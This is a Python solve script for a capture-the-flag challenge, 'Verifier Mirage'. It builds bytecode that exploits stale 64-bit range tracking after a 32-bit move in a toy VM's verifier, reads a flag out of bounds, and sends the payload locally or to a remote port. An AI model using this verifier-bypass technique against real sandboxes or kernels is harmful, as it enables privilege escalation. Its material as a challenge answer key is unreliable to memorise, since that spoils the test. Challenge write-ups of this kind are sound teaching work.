#!/usr/bin/env python3
"""Verifier Mirage (Pwn, id=86)

The verifier tracks a 64-bit scalar range (min,max) per register and a
pointer-provenance range.  MOV32_REG sets the runtime register to the low 32
bits of the source, and the verifier marks the destination scalar -- but it
only copies the *32-bit* range bookkeeping and leaves the 64-bit (min,max)
pair stale.  A later ADD64_REG therefore believes the addend is still 0 while
at runtime it is 0x1000, so the pointer arithmetic check passes and LDX can
read arena+0x1000, where the flag was copied.

Program:
    r2 = 0                 ; make the 64-bit scalar range [0,0]
    r3 = 0x1000
    r2 = (u32)r3           ; runtime 0x1000, verifier range stays [0,0]
    r4 = r1                ; keep scratch base pointer
    r1 += r2               ; verifier allows (thinks +0), runtime +0x1000
    repeat 7x: r0 = [r1+off]; [r4+off] = r0   ; copy flag qwords into scratch
    EXIT

Usage: python3 solve.py local | python3 solve.py HOST PORT
"""
import os, re, socket, struct, subprocess, sys

HERE = os.path.dirname(os.path.abspath(__file__))
FILES = os.path.join(HERE, "files")
OPS = dict(EXIT=0x00, MOV64_IMM=0x01, MOV64_REG=0x02, MOV32_REG=0x04,
           ADD64_REG=0x11, LDX=0x60, STX=0x70)

def insn(op, dst=0, src=0, off=0, imm=0):
    return struct.pack("<BBhi", OPS[op], (dst & 0xf) | ((src & 0xf) << 4), off, imm)

def build():
    prog = [insn("MOV64_IMM", 2, imm=0), insn("MOV64_IMM", 3, imm=0x1000),
            insn("MOV32_REG", 2, 3), insn("MOV64_REG", 4, 1),
            insn("ADD64_REG", 1, 2)]
    for off in range(0, 56, 8):
        prog += [insn("LDX", 0, 1, off), insn("STX", 4, 0, off)]
    prog += [insn("EXIT")]
    body = b"".join(prog)
    return struct.pack("<I", len(prog)) + body + struct.pack("<I", 0)

def run_local(payload):
    return subprocess.run(
        ["docker", "run", "--rm", "-i", "--platform", "linux/amd64",
         "-e", "FLAG=LISATHON{local_verifier_test_1234567890}",
         "-v", FILES + ":/w:ro", "-w", "/w", "fission-qa-clang18:noble", "/w/vm"],
        input=payload, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=20).stdout

def run_remote(host, port, payload, timeout=15):
    s = socket.create_connection((host, port), timeout=timeout)
    try:
        s.sendall(payload); s.shutdown(socket.SHUT_WR)
        out = b""
        while True:
            d = s.recv(4096)
            if not d: break
            out += d
        return out
    finally:
        s.close()

def extract(out):
    text = out.decode("latin1", "replace")
    m = re.search(r"scratch=([0-9a-fA-F]+)", text)
    if not m:
        return None, text
    data = bytes.fromhex(m.group(1))
    flag = data.split(b"\x00", 1)[0].decode("latin1", "replace")
    return flag, text

def main():
    payload = build()
    args = sys.argv[1:]
    if args and args[0] != "local":
        out = run_remote(args[0], int(args[1]), payload)
    else:
        out = run_local(payload)
    flag, text = extract(out)
    sys.stdout.write(text)
    if flag and flag.startswith("LISATHON{"):
        print("FLAG:", flag)
        return 0
    print("[-] flag not found", file=sys.stderr)
    return 1

if __name__ == "__main__":
    sys.exit(main())
